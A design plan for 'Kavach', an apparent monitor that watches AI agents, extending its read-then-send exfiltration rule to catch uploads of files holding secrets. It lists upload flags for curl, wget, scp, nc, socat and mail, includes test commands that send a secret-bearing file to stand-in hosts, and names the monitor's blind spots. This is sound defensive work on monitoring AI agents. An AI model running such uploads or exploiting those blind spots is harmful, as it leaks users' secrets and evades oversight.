# Plan: read-then-send also fires when the call sends the FILE a secret was read from (branch secret-file)

Date: 6 Dec 2026. Branch `secret-file`, cut from `logbook-v2` at 8c68727. Written before any code; its sha256 is in
docs/secret-file-plan.sha256.

## Owner decision (their words, 6 Dec ~15:10)

"Value or the secret's file (Recommended)": "Block when the secret value is in the call OR the call sends a file the
secret was read from (ATT&CK 'data read then sent', ATLAS AML.T0086). Needs a small build and one re-measure; should
catch curl -d @file without blocking ordinary sends."

Why: on the partial newonly-join-mb run, attack-target BLOCKs fell from 141 of 230 (old version) to 4 of 230; 131 of
the 138 lost were `CHANNEL-TAINT-GENERAL:read-then-send`. With `KAVACH_TAINT_SCOPE=value` the rule needs the secret
VALUE in the call text; an upload of the file (`curl -d @file`, `scp file host:`, `nc host port < file`) never shows
the value. The Atomic Red Team test on logbook-v2 (docs/atomic-red-team-result.md, branch atomic-red-team-test,
section 3) saw the same: three made-up commands that upload the very file holding the secret (a curl upload, a pipe
into nc, an scp) got the same answer with and without the secret history.

## Sources (exact wording, checked in the local copies)

* ATT&CK v20.1 (standards/enterprise-attack.json), AN2080 (Linux analytic of T1700): "An analyst observes an
  AI-associated process access data outside $AuthorizedAIDataScope$, followed within $EndpointExfilWindow$ by
  transfer-capable execution and an outbound connection from the same lineage to a destination outside
  $AuthorizedAIEndpoints$." Mutable element AuthorizedAIDataScope: "data paths/classes the AI application/service
  identity is permitted to access".
* AN2078 (SaaS analytic of T1700): "An analyst observes an AI agent access $ProtectedDataScope$, invoke a tool/API
  using that information or a derived payload, and the destination service record a successful transfer to a
  recipient, repository, tenant, domain, or service outside $AuthorizedAIDataFlows$."
* Note for the owner: the words "data read ... then sent" do not occur in either analytic. The passage that says
  "the data that was read is what is sent" is AN2078's "invoke a tool/API using that information"; AN2080 gives the
  order (access, then transfer-capable execution and an outbound connection). AN2080 is used for the Linux shell.
* ATLAS AML.T0086 (standards/ATLAS.yaml): "Sensitive information can be encoded into the tool's input parameters and
  transmitted to an adversary-controlled location (such as an inbox, document, or server)".
* The rule's registry sources stay: T1700 ("instruct enterprise AI agents to exfiltrate data") and AML.T0086.
* Severity: none of these states one. BLOCK stays the owner's choice (KAVACH_READ_THEN_SEND default block, owner
  decision 5, 6 Dec 2026, "Block (Recommended)"). Labelled Kavach's own choice.

## What changes

### 1. The rule (kavach/ministers/channel_send.py; id kept: CHANNEL-TAINT-GENERAL:read-then-send)

Under scope `value`, the SECRET row is in force for a call when EITHER
(a) a recorded secret value is contained in a string argument of the call (today, unchanged), OR
(b) the call SENDS the content of a file whose earlier read produced a `secret-seen` entry in this session tree:
    the call's `files-sent` paths (new call fact) intersect the `paths` of a deterministic `secret-seen` entry,
    exact path match after normalising (below). No substring, no file-name match.
Everything after that is today's chain, unchanged: CHANNEL's one destination reader (`channel_dest.read`,
`outbound()`: outbound only, loopback dropped), "the person gave it" (whole value in the root's first typed
message: lifted), a host the person named (read-then-send-named-host: ESCALATE, never allow), unread destinations
(no lift), switch KAVACH_READ_THEN_SEND. Scope `session` is unchanged (it already fires on any send). When the
ledger holds no values (sheet off / cut), the fallback stays session scope (CWE-636).
The result says which part fired (`diagnostics.via`: "value" or "file"; counts only, never a path or value in the
reason) and its facts_read names the secret-seen entry and the files-sent fact.

### 2. Facts through the logbook (kavach/facts.py; one writer each)

* `secret-seen` (writer VAULT, unchanged writer) gains two fields:
  - `paths`: normalised paths of the file(s) whose read produced the finding;
  - `paths_how`: how they were found, exactly one of
    - `finding-file`: the finding came from a fragment with its own file path (secret_seen.fragments: a read tool
      naming one path; one simple command reading exactly one file; a head/tail part with its coreutils header).
      Recorded: that fragment's path, normalised against the producing call's cwd.
    - `command-reads`: the finding came from the whole output with no file boundary (`cat a b`, pipelines, grep -r
      over files the reader names, a read tool with several paths). Recorded: every path the call reading says the
      producing call read (kavach/callfacts.read: shellparse reads for a shell command, actionkind.paths_of for a
      read tool), normalised. So `cat a b` with a secret records both a and b (Kavach cannot tell which held it).
    - `none`: no path is known (a sub-agent's report, the final answer, a command whose reads the reader does not
      name, e.g. a glob or a variable path). `paths` is empty; only part (a) can fire for that entry.
  - cwd of the producing call: from the call itself when the output arrives as context.tool_output; for a separate
    PostToolUse, from the coordinator's record of the latest evaluated call of the same agent with the same tool
    name and the same arguments (Claude Code sends both hooks for one tool use); none found: cwd unknown, relative
    paths stay relative (they then match only a send whose path is also relative with unknown cwd). VAULT's findings
    are computed exactly as today (same fragments, same gitleaks call, no cwd change); only the path record is new.
* `files-sent` (new call fact, writer COORDINATOR, reader CHANNEL, verdict-changing): the normalised local paths a
  call's SENDING commands upload, read by the shell reader (new Effects field `sent_files`, compare=False so no
  existing comparison changes). Rows, each from the program's manual (local copies with sha256 in
  ~/Desktop/kavach-data/standards/secret-file-sources/SHA256SUMS for curl 8.7.1, GNU Wget 1.25.0, BSD mail(1),
  Postfix sendmail(1); the others are already in reading_sources.json):
  - curl(1): `-d/--data @file`, `--data-ascii @file`, `--json @file` ("If you start the data with the letter @,
    the rest should be a file name to read the data from, or - if you want curl to read the data from stdin");
    `--data-binary @file` (same sentence form); `--data-urlencode @file` and `name@file` ("This makes curl load data
    from the given file", the forms with `=` are content); `-F/--form name=@file` and `name=<file` ("prefix the file
    name with an @ sign ... prefix the file name with the symbol <"; `;type=` etc. cut; `-` = stdin);
    `-T/--upload-file file` ("This transfers the specified local file to the remote URL"; `-` or `.` = stdin).
    `--data-raw` and `--form-string` never read a file ("without the special interpretation of the @ character").
  - wget(1): `--post-file=file` ("--post-file sends the contents of file"), `--body-file=file` ("--body-file sends
    the contents of file").
  - HTTPie / xh: every request item whose separator ends in `@` (`:@`, `==@`, `=@`, `:=@`, and the file field
    `name@file`, and a lone `@file` raw body) [HTTPIE-DOCS-ITEMS "File based separators"; HTTPIE-DOCS-RAW "Request
    data from a filename"]; redirected standard input is the raw body [HTTPIE-DOCS-RAW] unless -I/--ignore-stdin.
  - scp / rsync: the local source operands when the target is remote [OPENSSH-SCP `source ... target`; RSYNC-MAN
    Push "SRC ... [USER@]HOST:DEST"]. sftp: no row (its command line names no local file to upload; puts come from a
    batch file or typed input): uncovered.
  - nc / ncat in sending mode (OPENBSD-NC DATA TRANSFER "Any information input into one end of the connection will
    be output to the other end"; NMAP-NCAT), socat with an address `-`, STDIO or STDIN that is read [SOCAT-DOC
    "'-' for STDIO", STDIN "Uses file descriptor 0"], or a file address (GOPEN:/OPEN:, or the implicit GOPEN when "a
    '/' is found before the first ':'") that is read: the files on standard input.
  - mail / mailx / sendmail: the files on standard input (mail(1) "Sending Mail ... You are then expected to type in
    your message"; Postfix sendmail(1) "reads a message from standard input").
  - "On standard input" means: a `<` redirect of that command [BASH-REDIRECTION], or the command is the right side of
    a pipe whose left side is `cat FILE...` ("copies each FILE ... to standard output", coreutils.texi). For this the
    shell reader's SimpleCommand gets an additive `piped_from` (compare=False), set from the tree-sitter `pipeline`
    node. Not followed: filters between (`cat f | base64 | nc`), `tar c f | nc`, `ssh host < f`, variables and globs.
  - Paths: shellparse.norm_path against the call's cwd as the reader tracks it through `cd`; `~` stays the home
    marker (`/~/...`) on both sides; exact match.

### 3. Sub-agent merge

`secret-seen` keeps merge `union`, so its `paths` travel with the entry when a late-linked child joins its parent
(SessionLedger.merge_domain copies fields). A sub-agent of a known parent writes into the same domain already.

## Tests (tests/test_secret_file.py; made-up strings, the secret assembled at run time)

1. Secret read from `config.json` (Read tool and `cat config.json`), then `curl -d @config.json https://x.example`
   -> BLOCK read-then-send, via file.
2. Same send of a DIFFERENT file -> no read-then-send BLOCK.
3. Send to a host the person named in the first message -> read-then-send-named-host ESCALATE, never ALLOW.
4. Loopback (`curl -d @config.json http://127.0.0.1:8080`) -> nothing from this rule.
5. `scp config.json host.example:` -> BLOCK.
6. Read the secret file and write it locally (`cp config.json backup.json`, `cat config.json > b.json`) -> nothing
   from this rule.
7. Value in call still BLOCKs (unchanged).
8. Map on and off: same verdicts for 1, 2, 5.
9. Sub-agent reads, parent sends (same domain), and a late-linked child session reads, parent sends (merge) -> BLOCK.
10. The three Atomic Red Team shapes of the coordinator's note, written fresh with made-up names (a curl upload of
    the file, `cat file | nc host port`, scp of the file) -> BLOCK.
11. Reader rows: each manual row above gives `sent_files`; `--data-raw @x`, `--form-string x=@y`, `-d name=val`,
    `nc -l`, `nc -z`, a GET with `-o file` give none; `cd sub && curl -T f ...` normalises against `sub`.
12. secret-seen `paths` / `paths_how` for: read tool (finding-file), one-file command (finding-file), `cat a b`
    (command-reads, both), final answer (none).

Then: CHANNEL and logbook tests (tests/test_new_channel.py, test_logbook_v2.py, test_channel*.py), then the full suite
once; new failures listed, tests that pinned old behaviour separated.

## Measurement

MonitoringBench practice, honest then attacks, map on (default), every KAVACH_* unset, frozen copy of the commit at
~/Desktop/kavach-data/runs/secret-file-mb/code, detached, 2 workers, load gate 150, log/.pid/.done. Do not touch
logbook-v2-mb or local-monitor-mb (paused). Compare with newonly-join-mb (once its .done exists) and union-mb: honest
calls, attack-target calls, other attack calls, units; BLOCK and ESCALATE apart with Wilson 95% intervals; every
attack-target call that changed, with its rule. Note: secret-file is cut from logbook-v2, not from new-only-join, so
part of any difference against newonly-join-mb is logbook-v2's own change (its sample replay showed 0 changed rows
of 1,090); the comparison states that.

## What could go wrong

* `command-reads` over-records (`cat a b`): a later upload of b alone would block though only a held the secret.
  Stated, measured on honest practice.
* cwd pairing for a separate PostToolUse fails (different arguments object): paths stay relative and may not match;
  counted as a blind spot (the count of secret-seen entries with relative paths is reported).
* An honest flow that reads a config holding a key and then uploads that same file to an API on purpose is blocked
  unless the person gave the destination in the first message (that is the rule as decided).

## Stop rules

* If a needed reader row has no manual passage, leave it out and write "no source".
* If the honest BLOCK count rises above the newonly-join-mb honest BLOCK count by more than the attack-target BLOCKs
  gained, report it to the owner without tuning anything.
* No change to any other rule, threshold or switch default. No benchmark-specific path or name.
